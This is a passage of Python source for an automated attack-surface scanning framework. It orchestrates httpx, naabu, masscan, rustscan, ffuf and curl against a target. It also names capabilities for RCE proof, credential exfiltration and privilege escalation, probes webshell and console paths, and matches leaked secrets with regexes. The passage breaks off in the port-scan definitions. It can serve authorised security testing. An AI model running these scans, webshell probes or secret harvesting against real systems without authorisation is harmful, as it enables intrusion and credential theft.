#!/usr/bin/env python3
import argparse
import hashlib
import json
import os
import re
import shutil
import subprocess
import sys
import time
import urllib.parse

VERSION = "4.0.0"
PHASE = "surface"
SCHEMA_VERSION = 4
RESULT_SCHEMA = "84n.phase.result.v1"

TIMEOUTS = {"short": 120, "normal": 900, "long": 7200, "crawl": 1800}

CAP_OUTPUT_KIND = {
    "surface.httpx-probe": "live_urls",
    "surface.port-scan": "ports",
    "surface.service-id": "services",
    "surface.tech-detect": "technologies",
    "surface.waf-detect": "waf_cdn",
    "surface.cdn-detect": "cdn",
    "surface.tls-audit": "tls_audit",
    "surface.favicon-hash": "favicons",
    "surface.vhost-enum": "vhosts",
    "surface.dir-brute": "content",
    "surface.param-mine": "params",
    "surface.js-crawl": "urls",
    "surface.js-extract": "js_assets",
    "surface.url-harvest": "archive_urls",
    "surface.robots-sitemap": "wellknown",
    "surface.api-schema": "api_schema",
    "surface.cors-check": "cors",
    "surface.methods-check": "methods",
    "surface.host-header": "host_headers",
    "surface.cookie-audit": "cookies",
    "surface.error-leak": "errors",
    "surface.backup-files": "backups",
    "surface.upload-probe": "uploads",
    "surface.websocket-probe": "websockets",
    "surface.screenshot": "screenshots",
    "surface.rce-proof": "rce_proof",
    "surface.credential-exfil": "credentials",
    "surface.fs-impact": "fs_impact",
    "surface.privesc-persist": "privesc",
    "surface.exposure-proof": "exposure",
    "surface.report": "report",
}

KIND_PARSER = {
    "live_urls": "surface_live_json",
    "ports": "surface_port_json",
    "services": "surface_service_json",
    "technologies": "surface_tech_json",
    "waf_cdn": "surface_waf_json",
    "cdn": "surface_cdn_json",
    "tls_audit": "surface_tls_json",
    "favicons": "surface_favicon_json",
    "vhosts": "surface_vhost_json",
    "content": "surface_content_json",
    "params": "surface_params_json",
    "urls": "surface_url_json",
    "js_assets": "surface_js_json",
    "archive_urls": "surface_url_json",
    "wellknown": "surface_url_json",
    "api_schema": "surface_api_json",
    "cors": "surface_headers_json",
    "methods": "surface_headers_json",
    "host_headers": "surface_headers_json",
    "cookies": "surface_headers_json",
    "errors": "surface_text_json",
    "backups": "surface_content_json",
    "uploads": "surface_upload_json",
    "websockets": "surface_ws_json",
    "screenshots": "surface_screenshot_json",
    "rce_proof": "surface_proof_json",
    "credentials": "surface_secret_json",
    "fs_impact": "surface_text_json",
    "privesc": "surface_text_json",
    "exposure": "surface_proof_json",
    "report": "surface_text_json",
}

CAP_BINDINGS = {
    "surface.httpx-probe": [{"key": "hosts_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["scope", "subdomains", "hosts", "live_urls"], "phases": ["recon", "surface"]}}],
    "surface.port-scan": [{"key": "hosts_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["live_urls", "subdomains", "hosts"], "phases": ["recon", "surface"]}}],
    "surface.service-id": [{"key": "ports_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["ports", "live_urls"], "phases": ["recon", "surface"]}}],
    "surface.tech-detect": [{"key": "urls_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["live_urls", "urls", "vhosts"], "phases": ["recon", "surface"]}}],
    "surface.waf-detect": [{"key": "urls_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["live_urls", "urls"], "phases": ["recon", "surface"]}}],
    "surface.cdn-detect": [{"key": "hosts_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["subdomains", "live_urls", "hosts"], "phases": ["recon", "surface"]}}],
    "surface.tls-audit": [{"key": "hosts_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["subdomains", "live_urls"], "phases": ["recon", "surface"]}}],
    "surface.favicon-hash": [{"key": "urls_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["live_urls", "urls"], "phases": ["recon", "surface"]}}],
    "surface.vhost-enum": [{"key": "hosts_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["subdomains", "hosts", "live_urls"], "phases": ["recon", "surface"]}}],
    "surface.dir-brute": [{"key": "urls_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["live_urls", "urls", "vhosts"], "phases": ["recon", "surface"]}}],
    "surface.param-mine": [{"key": "urls_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["urls", "js_assets", "content", "api_schema", "live_urls"], "phases": ["recon", "surface"]}}],
    "surface.js-crawl": [{"key": "urls_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["live_urls", "urls", "content"], "phases": ["recon", "surface"]}}],
    "surface.js-extract": [{"key": "js_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["js_assets", "urls", "live_urls"], "phases": ["recon", "surface"]}}],
    "surface.url-harvest": [{"key": "hosts_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["subdomains", "hosts", "live_urls"], "phases": ["recon", "surface"]}}],
    "surface.api-schema": [{"key": "urls_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["live_urls", "urls", "js_assets"], "phases": ["recon", "surface"]}}],
    "surface.cors-check": [{"key": "urls_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["live_urls", "urls", "api_schema"], "phases": ["recon", "surface"]}}],
    "surface.host-header": [{"key": "urls_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["live_urls", "urls", "vhosts"], "phases": ["recon", "surface"]}}],
    "surface.cookie-audit": [{"key": "urls_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["live_urls", "urls"], "phases": ["recon", "surface"]}}],
    "surface.error-leak": [{"key": "urls_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["live_urls", "urls", "content"], "phases": ["recon", "surface"]}}],
    "surface.backup-files": [{"key": "urls_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["live_urls", "urls", "content"], "phases": ["recon", "surface"]}}],
    "surface.upload-probe": [{"key": "urls_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["live_urls", "urls", "content"], "phases": ["recon", "surface"]}}],
    "surface.websocket-probe": [{"key": "urls_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["live_urls", "urls"], "phases": ["recon", "surface"]}}],
    "surface.screenshot": [{"key": "urls_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["live_urls", "urls", "vhosts"], "phases": ["recon", "surface"]}}],
    "surface.rce-proof": [{"key": "urls_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["urls", "live_urls", "params", "content", "uploads"], "phases": ["recon", "surface"]}}],
    "surface.credential-exfil": [{"key": "urls_from", "type": "output", "mode": "file", "required": False, "accepts": {"kinds": ["urls", "live_urls", "js_assets", "params"], "phases": ["recon", "surface"]}}],
    "surface.report": [{"key": "surface_from", "type": "output", "mode": "json", "required": False, "accepts": {"kinds": ["live_urls", "ports", "services", "technologies", "urls", "content", "params", "vhosts", "api_schema", "screenshots"], "phases": ["surface", "recon"]}}],
}

WORDLISTS = {
    "dirs": ["raft-medium-directories.txt", "directory-list-2.3-medium.txt", "common.txt"],
    "files": ["raft-medium-files.txt", "common.txt"],
    "vhost": ["subdomains-top1million-5000.txt", "namelist.txt"],
    "params": ["burp-parameter-names.txt", "objects.txt"],
    "backup": ["backup-files.txt"],
    "users": ["top-usernames-shortlist.txt"],
    "paths": ["raft-medium-directories.txt", "common.txt"],
}

WORDLIST_DIRS = [
    os.path.expanduser("~/SecLists/Discovery/Web-Content"),
    "/usr/share/seclists/Discovery/Web-Content",
    "/usr/share/wordlists/seclists/Discovery/Web-Content",
]


def _resolve_wordlist(key):
    env_dir = os.environ.get("E84N_WORDLISTS_DIR", "").strip()
    candidates = []
    if env_dir:
        for sub in ("", "84n-wl", "Discovery/Web-Content", "Discovery/DNS", "Usernames"):
            candidates.append(os.path.join(env_dir, sub))
        candidates.append(env_dir)
    candidates.extend(WORDLIST_DIRS)
    if key == "vhost":
        candidates.extend([os.path.expanduser("~/SecLists/Discovery/DNS"), "/usr/share/seclists/Discovery/DNS", "/usr/share/wordlists/seclists/Discovery/DNS"])
    for base in candidates:
        for name in WORDLISTS.get(key, []):
            p = os.path.join(base, name)
            if os.path.isfile(p):
                return p, p, False
    if env_dir:
        for root, _dirs, files in os.walk(env_dir):
            for name in WORDLISTS.get(key, []):
                if name in files:
                    p = os.path.join(root, name)
                    return p, p, False
    return "", "", True


FALLBACK = {
    "dirs": ["admin", "api", "app", "assets", "backup", "bin", "cgi-bin", "config", "console", "css", "dashboard", "docs", "download", "files", "images", "img", "include", "js", "logs", "old", "private", "server-status", "static", "tmp", "upload", "uploads", "vendor", "wp-admin", "wp-content", "wp-json"],
    "files": ["index.php", "index.html", "index.jsp", "index.aspx", "robots.txt", "sitemap.xml", "config.php", "settings.php", ".env", ".git/config", "composer.json", "package.json", "readme.md", "web.config", "Dockerfile"],
    "vhost": ["dev", "staging", "test", "qa", "admin", "internal", "intranet", "api", "portal", "vpn", "mail", "git", "jenkins", "grafana", "kibana", "prometheus"],
    "params": ["id", "page", "file", "path", "url", "cmd", "exec", "query", "search", "name", "user", "redirect", "view", "dir", "action", "debug", "lang", "template", "callback"],
    "backup": [".bak", ".old", ".orig", "~", ".swp", ".save", ".zip", ".tar.gz", ".sql", ".copy", ".1"],
    "users": ["admin", "root", "user", "test", "guest", "administrator"],
    "paths": ["admin", "api", "app", "backup", "config", "console", "debug", "dev", "docs", "files", "internal", "logs", "old", "private", "server-status", "static", "tmp", "upload", "uploads"],
}

CAPS = []


def A(name, out, steps, post=None, timeout="normal", bindings=None, output_kind=None, wordlist_refs=None):
    return {
        "name": " ".join(str(name).upper().split()),
        "out": out,
        "steps": steps,
        "post": post,
        "timeout": timeout,
        "bindings": bindings or [],
        "output_kind": output_kind,
        "wordlist_refs": wordlist_refs or [],
    }


def cap(cid, title, family, inputs, providers, actions, discover=None):
    CAPS.append({
        "id": cid,
        "title": title,
        "phase": PHASE,
        "family": family,
        "inputs": [{"name": n, "required": r, "default": d} for n, r, d in inputs],
        "providers": providers,
        "discover": discover,
        "actions": actions,
    })


def cu(*a):
    return ["curl", "-sk", "-m", "25", "-i", *a]


def cuo(*a):
    return ["curl", "-sk", "-m", "25", "-o", "-", *a]


ANSI = re.compile(r"\x1b\[[0-9;]*[A-Za-z]")


def strip_ansi(t):
    return ANSI.sub("", t)


def dedupe(t):
    seen = set()
    out = []
    for line in t.splitlines():
        k = line.rstrip()
        if k and k not in seen:
            seen.add(k)
            out.append(k)
    return "\n".join(out)


def sort_unique(t):
    return "\n".join(sorted(set(x for x in (l.strip() for l in t.splitlines()) if x)))


def json_pretty(t):
    try:
        return json.dumps(json.loads(t), indent=2)
    except Exception:
        return t


def grep_rce(t):
    pat = re.compile(r"(uid=\d+|gid=\d+|groups=|^[a-z0-9_.-]+$|Linux \S+|Microsoft Windows|Darwin Kernel|root:|\bwww-data\b|\bapache\b|\bnginx\b)")
    hits = [l.strip() for l in t.splitlines() if pat.search(l)]
    return "\n".join(hits) if hits else t


def grep_creds(t):
    pat = re.compile(r"(AKIA[0-9A-Z]{16}|ASIA[0-9A-Z]{16}|-----BEGIN [A-Z ]+PRIVATE KEY-----|gh[pousr]_[A-Za-z0-9]{20,}|xox[baprs]-|sk_live_|sk_test_|password|passwd|secret|token|api[_-]?key|DB_|DATABASE_URL|AWS_|SMTP_)", re.I)
    hits = [l.strip() for l in t.splitlines() if pat.search(l)]
    return "\n".join(hits) if hits else t


def grep_paths(t):
    pat = re.compile(r"(^/|/[A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+|\.\./|root:x:|/etc/|/home/|/var/|C:\\\\|/root/|/proc/)")
    hits = [l.strip() for l in t.splitlines() if pat.search(l)]
    return "\n".join(hits) if hits else t


def grep_urls(t):
    pat = re.compile(r"https?://[^\s\"'<>]+")
    return "\n".join(sorted(set(pat.findall(t))))


def _infer_kind(cap_id, action):
    explicit = action.get("output_kind") if isinstance(action, dict) else None
    if explicit:
        return explicit
    return CAP_OUTPUT_KIND.get(cap_id, "text")


def _parse_evidence(kind, text):
    lines = [l for l in str(text).splitlines() if l.strip()]
    assets = []
    seen = set()

    def add(k, v, attrs=None):
        v = str(v).strip().strip('",\'')
        if not v or (k, v) in seen:
            return
        seen.add((k, v))
        assets.append({"kind": k, "key": v, "attrs": attrs or {}})

    for line in lines:
        s = line.strip()
        for m in re.findall(r"https?://[^\s'\"<>]+", s):
            add("url", m)
        for m in re.findall(r"\b(?:\d{1,3}\.){3}\d{1,3}(?::\d{1,5})?\b", s):
            add("ip", m)
        for m in re.findall(r"[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}", s):
            add("email", m)
        if kind in ("ports", "services"):
            for m in re.findall(r"(?m)^(\d{1,5})/(?:tcp|udp)\s+open\s+(\S+)", s):
                add("service", m[0] + "/" + m[1], {"port": m[0], "service": m[1]})
            for m in re.findall(r"(?m)^(\d{1,5})/(?:tcp|udp)\s+(\S+)", s):
                add("port", m[0], {"state": m[1]})
        if kind in ("technologies", "waf_cdn", "cdn", "tls_audit", "favicons", "cookies", "headers"):
            for m in re.findall(r"\b(nginx|apache|iis|tomcat|jetty|cloudflare|akamai|fastly|sucuri|imperva|f5|wordpress|drupal|joomla|react|angular|vue|next\.js|nuxt|laravel|django|flask|spring|express|php|asp\.net|graphql|jenkins|grafana|kibana|gitlab)\b", s, re.I):
                add("technology", m.lower())
        if kind in ("params", "content", "urls", "archive_urls", "api_schema", "vhosts", "live_urls", "backups", "js_assets"):
            for m in re.findall(r"(?:[?&])([A-Za-z_][A-Za-z0-9_]{1,40})=", s):
                add("param", m)
            for m in re.findall(r"(?<![\w/])(/[A-Za-z0-9_.\-/]{1,120})", s):
                add("path", m)
            for m in re.findall(r"\b(?:[a-zA-Z0-9-]+\.)+[a-zA-Z]{2,}\b", s):
                add("host", m)
        if kind in ("js_assets", "credentials", "rce_proof", "exposure"):
            for m in re.findall(r"(?:AKIA[0-9A-Z]{16}|ASIA[0-9A-Z]{16}|AIza[0-9A-Za-z_\-]{35}|gh[pousr]_[A-Za-z0-9]{20,}|sk_live_[A-Za-z0-9]{16,}|eyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}|api[_-]?key|token|password|secret)", s, re.I):
                add("secret", m)
        if kind in ("headers", "cors", "methods", "host_headers"):
            for m in re.findall(r"(?i)\b(access-control-allow-origin|access-control-allow-credentials|x-forwarded-host|x-powered-by|server|allow|set-cookie)\b", s):
                add("header", m.lower())
        if kind in ("rce_proof", "exposure", "privesc", "credentials"):
            for m in re.findall(r"\b(uid=\d+\([^)]*\)|root|www-data|administrator|SYSTEM)\b", s):
                add("proof", m)
        if kind in ("screenshots", "report", "text", "errors", "uploads", "websockets"):
            if len(s) > 3:
                add("line", s[:240])

    findings = []
    for line in lines:
        s = line.strip()
        if re.search(r"(vulnerab|exposed|secret|admin|login|debug|traceback|stack trace|token|password|rce|shell|upload|websocket|misconfig|cors)", s, re.I):
            findings.append({"title": s[:120], "detail": s[:500], "severity": "info", "confidence": 0.5, "evidence_ref": kind})
    return {"schema_version": "v1", "assets": assets, "findings": findings[:200], "unparsed_count": max(0, len(lines) - len(assets))}


class Ctx:
    def __init__(self, target, outdir, inputs):
        self.target = target
        self.outdir = outdir
        self.rawdir = os.path.join(outdir, "raw")
        self.artifacts = os.path.join(outdir, "artifacts")
        self.markers = os.path.join(outdir, "markers")
        self.loot = os.path.join(outdir, "loot")
        self.chain_dir = os.path.join(outdir, "chain")
        for d in (self.rawdir, self.artifacts, self.markers, self.loot, self.chain_dir):
            os.makedirs(d, exist_ok=True)
        self.inputs = dict(inputs)
        url = target if "://" in target else "https://" + target
        p = urllib.parse.urlsplit(url)
        self.tokens = {
            "target": target,
            "url": url,
            "outdir": outdir,
            "artifacts": self.artifacts,
            "markers": self.markers,
            "loot": self.loot,
            "targets": "",
            "host": p.hostname or target,
            "scheme": p.scheme or "https",
            "port": str(p.port or (443 if (p.scheme or "https") == "https" else 80)),
            "prev": os.devnull,
            "chain_dir": self.chain_dir,
        }
        self.tokens["base"] = "{}://{}:{}".format(self.tokens["scheme"], self.tokens["host"], self.tokens["port"])
        self.tokens["root"] = "{}://{}".format(self.tokens["scheme"], self.tokens["host"])
        for k, v in self.inputs.items():
            if v:
                self.tokens[k] = str(v)
        self.missing = set()
        self.clean = []
        self.files = []
        self.steps = []
        self.errors = []
        self.input_outputs = []
        self.bindings = {}
        self.wordlists_used = []
        self.started_at = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
        self.t0 = time.time()
        self.kind = "text"
        self.parser_id = "surface_text_json"
        self.output_contract = {}
        self._load_bindings()

    def _load_bindings(self):
        spec = self.inputs.get("input_bindings") or os.environ.get("E84N_INPUT_BINDINGS", "")
        data = {}
        if spec:
            try:
                if isinstance(spec, str) and os.path.isfile(spec):
                    data = json.loads(open(spec, encoding="utf-8").read())
                elif isinstance(spec, str) and spec.strip().startswith("{"):
                    data = json.loads(spec)
            except Exception as ex:
                self.errors.append("input_bindings_parse: {}".format(ex))
        if not data and self.inputs.get("input_output"):
            data = {"input_output": self.inputs.get("input_output")}
        bind_dir = os.path.join(self.outdir, "bindings")
        if data:
            os.makedirs(bind_dir, exist_ok=True)
        for key, val in (data or {}).items():
            path = ""
            meta = {"input_key": key}
            try:
                if isinstance(val, dict):
                    for mk in ("output_id", "source_action", "source_timestamp", "source_capability", "source_phase"):
                        if val.get(mk) is not None:
                            meta[mk] = val.get(mk)
                    candidate = val.get("path") or val.get("artifact_path") or val.get("file") or val.get("out_file")
                    if candidate and os.path.isfile(str(candidate)):
                        path = str(candidate)
                    elif candidate and os.path.isfile(os.path.join(self.outdir, str(candidate))):
                        path = os.path.join(self.outdir, str(candidate))
                    elif isinstance(val.get("lines"), list):
                        path = os.path.join(bind_dir, "{}.txt".format(norm(str(key)) or "bound"))
                        open(path, "w", encoding="utf-8").write("\n".join(str(x) for x in val["lines"]) + "\n")
                    elif val.get("json") is not None:
                        path = os.path.join(bind_dir, "{}.json".format(norm(str(key)) or "bound"))
                        open(path, "w", encoding="utf-8").write(json.dumps(val["json"], indent=2))
                elif isinstance(val, list):
                    path = os.path.join(bind_dir, "{}.txt".format(norm(str(key)) or "bound"))
                    open(path, "w", encoding="utf-8").write("\n".join(str(x) for x in val) + "\n")
                elif isinstance(val, str):
                    if os.path.isfile(val):
                        path = val
                    elif os.path.isfile(os.path.join(self.outdir, val)):
                        path = os.path.join(self.outdir, val)
                    else:
                        path = os.path.join(bind_dir, "{}.txt".format(norm(str(key)) or "bound"))
                        open(path, "w", encoding="utf-8").write(val + "\n")
            except Exception as ex:
                self.errors.append("input_binding_{}: {}".format(key, ex))
            if path:
                self.bindings[str(key)] = path
                meta["path"] = path
                self.input_outputs.append(meta)
                sk = re.sub(r"[^A-Za-z0-9]+", "_", str(key)).strip("_")
                base = re.sub(r"_from$", "", sk)
                for tok in (key, "bound_" + sk, "bound_" + sk + "_file", "bound_" + base, "bound_" + base + "_file", base + "_file", key + "_file"):
                    self.tokens[tok] = path
                os.environ["E84N_INPUT_" + sk.upper()] = path

    def render(self, s):
        s = re.sub(r"\{wl:([a-z_]+)\}", lambda m: self.wordlist(m.group(1)), s)
        return re.sub(r"\{([a-z_]+)\}", lambda m: self.tokens.get(m.group(1), m.group(0)), s)

    def wordlist(self, key):
        path, source, fallback = _resolve_wordlist(key)
        if not path:
            path = os.path.join(self.artifacts, "wl_{}.txt".format(key))
            if not os.path.exists(path):
                with open(path, "w") as f:
                    f.write("\n".join(FALLBACK.get(key, [])) + "\n")
            source = path
        self.wordlists_used.append({"name": key, "path": path, "source": source, "fallback": bool(fallback)})
        return path

    def marker(self, name, body):
        path = os.path.join(self.markers, name)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w") as f:
            f.write(body)
        return path

    def step(self, label, binary, argv, act):
        started = time.time()
        raw = os.path.join(self.rawdir, act["out"] + ".raw")
        os.makedirs(os.path.dirname(raw), exist_ok=True)
        idx = len(self.steps)
        sdir = os.path.join(self.chain_dir, "{:02d}_{}".format(idx, norm(label) or "step"))
        os.makedirs(sdir, exist_ok=True)
        step_out = os.path.join(sdir, "stdout.txt")
        open(step_out, "w").close()
        exe = shutil.which(binary)
        if not exe:
            self.missing.add(binary)
            body = ""
            rc = 127
            with open(raw, "a") as f:
                f.write("=== [{}] provider={}\ncmd: <binary missing>\nexit: 127\n---\n".format(label, binary))
        else:
            args = [exe] + [self.render(a) for a in argv[1:]]
            limit = TIMEOUTS.get(act["timeout"], TIMEOUTS["normal"])
            with open(raw, "a") as f:
                f.write("=== [{}] provider={}\ncmd: {}\n".format(label, binary, " ".join(args)))
                try:
                    r = subprocess.run(args, capture_output=True, text=True, errors="replace", timeout=limit)
                    body = (r.stdout or "") + (("\n" + r.stderr) if r.stderr else "")
                    rc = r.returncode
                except subprocess.TimeoutExpired as e:
                    out = e.stdout.decode(errors="replace") if isinstance(e.stdout, bytes) else (e.stdout or "")
                    body = out + "\n<TIMEOUT>"
                    rc = 124
                except Exception as e:
                    body = "<ERROR> {}".format(e)
                    rc = 1
                f.write("exit: {}\n---\n{}\n".format(rc, body))
        open(step_out, "w", encoding="utf-8", errors="ignore").write(body)
        self.clean.append(strip_ansi(body))
        duration = int((time.time() - started) * 1000)
        self.steps.append({
            "name": str(label),
            "provider": binary,
            "argv": [binary] + [str(x) for x in argv[1:]],
            "role": "resolve" if idx == 0 else "probe",
            "required": False,
            "continue_on_fail": True,
            "exit_code": rc,
            "duration_ms": duration,
            "stderr": "",
            "output_artifact": os.path.relpath(step_out, self.outdir),
            "parser": getattr(self, "parser_id", "surface_text_json"),
        })
        if rc not in (0, 1) and rc != 127:
            self.errors.append("step {} exit={}".format(label, rc))
        if rc == 127:
            self.errors.append("provider missing: {}".format(binary))
        self.tokens["prev"] = step_out
        return rc

    def flush(self, act):
        text = "\n".join(self.clean)
        if act.get("post"):
            text = act["post"](text)
        out = os.path.join(self.outdir, act["out"])
        os.makedirs(os.path.dirname(out), exist_ok=True)
        with open(out, "w") as f:
            f.write(text + "\n")
        digest = hashlib.sha256(text.encode()).hexdigest()
        with open(out + ".sha256", "w") as f:
            f.write(digest + "\n")
        print(text)
        print("\n[out_file] {}".format(out))
        print("[sha256] {}".format(digest))
        if self.missing:
            print("[missing_tools] {}".format(",".join(sorted(self.missing))))

        # v4 structured envelope + output manifest
        parsed = _parse_evidence(self.kind, text)
        finished_at = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
        duration_ms = int((time.time() - self.t0) * 1000)
        out_rel = os.path.relpath(out, self.outdir)
        raw_rel = os.path.relpath(os.path.join(self.rawdir, act["out"] + ".raw"), self.outdir)
        artifacts = [
            {"kind": self.kind, "path": out_rel, "lines": len([l for l in text.splitlines() if l.strip()]), "size": os.path.getsize(out), "sha256": digest, "parser": self.parser_id},
            {"kind": "raw", "path": raw_rel, "size": os.path.getsize(os.path.join(self.rawdir, act["out"] + ".raw")) if os.path.exists(os.path.join(self.rawdir, act["out"] + ".raw")) else 0},
        ]
        outputs = [{
            "kind": self.kind,
            "schema": "84n.output.v1",
            "parser_id": self.parser_id,
            "path": out_rel,
            "preview": text[:4000],
            "tags": ["surface", self.kind],
            "parsed": parsed,
            "artifacts": artifacts,
        }]
        status = "done"
        if self.errors and text.strip():
            status = "partial"
        if not text.strip():
            status = "failed"
        envelope = {
            "schema": RESULT_SCHEMA,
            "phase": "surface",
            "capability_id": self.cap_id,
            "action": act["name"],
            "target": self.target,
            "status": status,
            "exit_code": 0 if status != "failed" else 1,
            "started_at": self.started_at,
            "finished_at": finished_at,
            "duration_ms": duration_ms,
            "steps": self.steps,
            "artifacts": artifacts,
            "outputs": outputs,
            "parsed": parsed,
            "input_outputs": self.input_outputs,
            "errors": self.errors,
            "wordlists_used": self.wordlists_used,
            "output_contract": self.output_contract,
        }
        try:
            result_path = os.environ.get("E84N_RESULT_PATH", "").strip()
            json_arg = self.inputs.get("json_result")
            if not result_path and json_arg and json_arg != "true":
                result_path = str(json_arg)
            if not result_path:
                result_path = os.path.join(self.outdir, "result.json")
            os.makedirs(os.path.dirname(result_path), exist_ok=True)
            open(result_path, "w", encoding="utf-8").write(json.dumps(envelope, indent=2))
            open(os.path.join(self.outdir, "outputs.json"), "w", encoding="utf-8").write(json.dumps({
                "schema": "84n.outputs.v1",
                "phase": "surface",
                "capability_id": self.cap_id,
                "action": act["name"],
                "target": self.target,
                "created_at": finished_at,
                "outputs": outputs,
                "input_outputs": self.input_outputs,
            }, indent=2))
        except Exception as ex:
            self.errors.append("envelope_write: {}".format(ex))


def discover_live(ctx):
    path = os.path.join(ctx.artifacts, "live_targets.txt")
    hosts = []
    exe = shutil.which("httpx")
    if exe:
        try:
            r = subprocess.run([exe, "-silent", "-u", ctx.tokens["url"], "-ports", "80,443,8080,8443,8000,8888,3000,5000"], capture_output=True, text=True, timeout=300)
            hosts = [l.strip() for l in r.stdout.splitlines() if l.strip()]
        except Exception:
            hosts = []
    if not hosts:
        hosts = [ctx.tokens["url"]]
    with open(path, "w") as f:
        f.write("\n".join(hosts) + "\n")
    ctx.tokens["targets"] = path
    return path


def discover_dirs(ctx):
    path = os.path.join(ctx.artifacts, "found_dirs.txt")
    exe = shutil.which("ffuf")
    found = []
    if exe:
        try:
            r = subprocess.run([exe, "-u", ctx.tokens["url"] + "/FUZZ", "-w", ctx.wordlist("dirs"), "-mc", "200,204,301,302,307,401,403", "-ac", "-acc", "-t", "40", "-timeout", "12", "-s"], capture_output=True, text=True, timeout=600)
            for line in r.stdout.splitlines():
                seg = line.split()
                if seg:
                    found.append(ctx.tokens["url"].rstrip("/") + "/" + seg[0].strip("/"))
        except Exception:
            found = []
    if not found:
        found = [ctx.tokens["url"]]
    with open(path, "w") as f:
        f.write("\n".join(found) + "\n")
    ctx.tokens["targets"] = path
    return path


def discover_params(ctx):
    path = os.path.join(ctx.artifacts, "live_params.txt")
    names = FALLBACK["params"]
    for wl in WORDLISTS["params"]:
        if os.path.exists(wl):
            with open(wl) as f:
                names = [l.strip() for l in f if l.strip()][:120]
            break
    urls = ["{}?{}={}".format(ctx.tokens["url"].rstrip("/"), n, "1") for n in names]
    with open(path, "w") as f:
        f.write("\n".join(urls) + "\n")
    ctx.tokens["targets"] = path
    return path


def discover_shell(ctx):
    path = os.path.join(ctx.artifacts, "shell_candidates.txt")
    cands = ["shell.php", "cmd.php", "exec.php", "console", "actuator/env", "actuator/heapdump", "jolokia/exec", "manager/html", "script", "api/v1/exec", "cgi-bin/", "server-status"]
    shell = ctx.tokens.get("shell") or "shell.php"
    urls = [ctx.tokens["url"].rstrip("/") + "/" + shell]
    urls += [ctx.tokens["url"].rstrip("/") + "/" + c for c in cands]
    with open(path, "w") as f:
        f.write("\n".join(urls) + "\n")
    ctx.tokens["targets"] = path
    return path


cap("surface.httpx-probe", "Live host, scheme and status probing", "probe",
    [("target", True, None), ("ports", False, "80,443,8080,8443,8000,8888")],
    ["httpx", "dnsx", "curl"],
    [
        A("probe target", "output/live.txt", [("httpx", "httpx", ["httpx", "-silent", "-u", "{target}", "-ports", "{ports}", "-status-code", "-title", "-tech-detect", "-follow-redirects", "-threads", "30"])], post=dedupe),
        A("probe http", "output/live_http.txt", [("httpx", "httpx", ["httpx", "-silent", "-u", "{host}", "-ports", "{ports}", "-no-fallback", "-scheme", "http"])], post=dedupe),
        A("probe https", "output/live_https.txt", [("httpx", "httpx", ["httpx", "-silent", "-u", "{host}", "-ports", "{ports}", "-no-fallback", "-scheme", "https"])], post=dedupe),
        A("probe status", "output/status.txt", [("httpx", "httpx", ["httpx", "-silent", "-u", "{url}", "-mc", "all", "-status-code", "-path", "/"])], post=dedupe),
        A("probe cdn", "output/live_cdn.txt", [("httpx", "httpx", ["httpx", "-silent", "-u", "{url}", "-cdn", "-cdn-name"])], post=dedupe),
        A("probe tls", "output/live_tls.txt", [("httpx", "httpx", ["httpx", "-silent", "-u", "{url}", "-tls-grab", "-json"])], post=json_pretty),
        A("probe headers", "output/headers.txt", [("curl", "curl", cu("-X", "HEAD", "{url}"))], post=dedupe),
        A("probe redirect", "output/redirect.txt", [("curl", "curl", cuo("-L", "-w", "\n%{url_effective} %{http_code} %{num_redirects}\n", "{url}"))]),
        A("probe timing", "output/timing.txt", [("curl", "curl", cuo("-o", "/dev/null", "-w", "dns=%{time_namelookup} connect=%{time_connect} tls=%{time_appconnect} total=%{time_total}\n", "{url}"))]),
        A("probe dns", "output/dns.txt", [("dnsx", "dnsx", ["dnsx", "-silent", "-a", "-resp", "-d", "{host}"])]),
        A("probe chain", "output/chain.txt", [("httpx", "httpx", ["httpx", "-silent", "-l", "{targets}", "-mc", "200,201,204,301,302,401,403", "-status-code"])], post=dedupe, timeout="crawl"),
    ], discover=discover_live)

cap("surface.port-scan", "Port discovery and reachability", "probe",
    [("target", True, None), ("top_ports", False, "1000"), ("rate", False, "2000")],
    ["naabu", "masscan", "nmap", "rustscan"],
    [
        A("scan top", "output/ports_top.txt", [("naabu", "naabu", ["naabu", "-host", "{host}", "-top-ports", "{top_ports}", "-rate", "{rate}", "-silent"])], post=sort_unique),
        A("scan full", "output/ports_full.txt", [("naabu", "naabu", ["naabu", "-host", "{host}", "-p", "-", "-rate", "{rate}", "-silent"])], post=sort_unique, timeout="long"),
        A("scan masscan", "output/ports_masscan.txt", [("masscan", "masscan", ["masscan", "{host}", "-p1-65535", "--rate", "{rate}", "--wait", "3"])], post=sort_unique, timeout="long"),
        A("scan rustscan", "output/ports_rustscan.txt", [("rustscan", "rustscan", ["rustscan", "-a", "{host}", "--range", "1-65535", "--ulimit", "5000", "-g"])], post=sort_unique, timeout="long"),
